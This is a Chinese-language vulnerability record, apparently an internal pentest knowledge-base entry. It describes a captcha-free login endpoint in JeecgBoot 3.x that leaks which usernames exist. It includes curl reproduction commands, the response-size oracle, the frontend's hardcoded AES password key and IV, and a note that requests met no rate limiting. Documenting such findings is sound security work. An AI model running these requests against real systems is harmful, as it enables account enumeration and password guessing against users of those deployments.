# JeecgBoot /advert/custom/counterLogin 免验证码 + 用户名存在性 oracle

## 前置
- JeecgBoot 3.x（本例 3.9.3）；真实前缀 `/jeecgboot`（取 `/_app.config.js` 的 `VITE_GLOB_API_URL`；`/jeecg-boot` 回 20085B SPA HTML = 假阳性）。
- 零账号 / 零 Cookie / 零 token；POST + `Content-Type: application/json`。
- 通道：`curl -sk --noproxy '*'` 直连；串行 ≥1.5s。
- DTO 字段名取自同站 `v3/api-docs`（`POST /advert/custom/counterLogin` body=JSONObject，summary「手机号登录接口」operationId=phoneLogin_1），不要猜名。

## 0) 门基线（必做，否则分不清「anon 放行」与「全站不鉴权」）
```
GET /jeecgboot/advert/custom/list → 401 / 93B {"message":"token为空!"}
```
⇒ advert 的 GET 族仍在 Shiro token 门内，下面两叶是白名单放行。

## 1) 两叶都穿过 Shiro 门（零凭据进业务层）
```
POST /jeecgboot/advert/custom/counterLogin   body {}   → 200 / 111B {"code":500,"message":"该用户不存在，请注册"}
POST /jeecgboot/advert/custom/login          body {}   → 200 /  96B {"code":500,"message":"验证码无效"}
```

## 2) 同模块内验证码策略不一致（核心增量）
- `login` 叶：任何 body（空体 / 全 DTO 空 captcha / captcha=1234+随机 checkKey / 换随机用户名）恒 200 / 96B，「验证码无效」/「验证码错误」→ 验证码校验**前置于**用户名比对。
- `counterLogin` 叶：`{phone:"10000000000"}`、`{phone:"10000000000",smsCode:"000000"}`、`{phone:"abc"}` 四发（含空体）全 200 / 111B「该用户不存在，请注册」→ phone/smsCode 两维零梯度，**不要求验证码**。

## 3) 用户名存在性 oracle（唯一变量 = username）
```
POST /jeecgboot/advert/custom/counterLogin  {"username":"admin"}          → 200 / 105B {"code":500,"message":"用户名或密码错误"}
POST /jeecgboot/advert/custom/counterLogin  {"username":"qaws7uflyjv4"}   → 200 / 111B {"code":500,"message":"该用户不存在，请注册"}
```
- 判据：105B「用户名或密码错误」= 该用户名在 advert 客户表存在；111B「该用户不存在，请注册」= 不存在。
- 证伪条件：若随机串也回 105B，则 oracle 不成立（实测回 111B）。
- 口令字段不参与判定：只传 username 亦回 105B，无法区分「用户存在」与「口令错误」两个子分支。

## 复现脚本段
```bash
H='https://<HOST>'; P='/jeecgboot'; J='Content-Type: application/json'
C=(--noproxy '*' -sk -m 20 -H "$J")
curl "${C[@]}" -d '{}'                                        "$H$P/advert/custom/counterLogin"
curl "${C[@]}" -d '{}'                                        "$H$P/advert/custom/login"
curl "${C[@]}" -d '{"username":"admin"}'                      "$H$P/advert/custom/counterLogin"
curl "${C[@]}" -d '{"username":"qaws7uflyjv4"}'               "$H$P/advert/custom/counterLogin"
curl "${C[@]}" -d '{"phone":"10000000000","smsCode":"000000"}' "$H$P/advert/custom/counterLogin"
curl "${C[@]}" "$H$P/advert/custom/list"      # 阴性：401/93B token为空
```
口令字段若需提交，本站前端用公开 AES-128-CBC（key=1234567890adbcde / iv=1234567890hjlkew，另可从匿名 `GET /sys/getEncryptedString` 现取），base64 后放入 password；换部署必须重新取值。

## 频控观察
同一叶 1 分钟内 7 发（空体/单字段/加密口令），无 429、无 Retry-After、无锁定提示，每次即时返回。

## 影响边界（如实）
- 未取得任何 token/JWT/Cookie/session（响应的 result 恒 null，无 Set-Cookie / x-access-token）。
- 未破解口令：admin/123456、admin/admin、随机标记三组控制项全部失败，未做字典/批量。
- 未读到客户表业务数据（custom/page|list 仍 401）。
- 定 medium：与 /sys/mLogin 免验证码+枚举同类，但入口、Controller、用户表均不同，且本条额外证明「同一自研模块内两个登录叶验证码策略不一致」。

## 与既有条目的区别
- kb#29208 = `/sys/mLogin`（sys 用户表）用户名 oracle。
- 本条 = `/advert/custom/counterLogin`（advert 客户表），是独立于 /sys 的第二个免验证码认证面，且附带同模块 `login` 叶的验证码对照。
- 顺带线索（未深挖）：`GET /sys/checkCaptcha` → 200/127B `{"code":405,"message":"不支持GET请求方法，支持以下POST、"}`,说明该叶也在 anon 名单内，值得单独判它是否为 /sys/login 验证码门的旁路。

## 常见失败原因
1. 前缀猜 `/jeecg-boot` → 20085B SPA HTML，误判端点不存在或存在。
2. 只打 GET 方法就判「advert 整族 401」→ 假阴性；本族 anon 差异在 POST 叶上。
3. 走平台 mitm 代理 → TLS EOF / 改写响应。
4. 拿空体响应当「接口不存在」：空体就落到账号查库分支正是本缺陷的证据。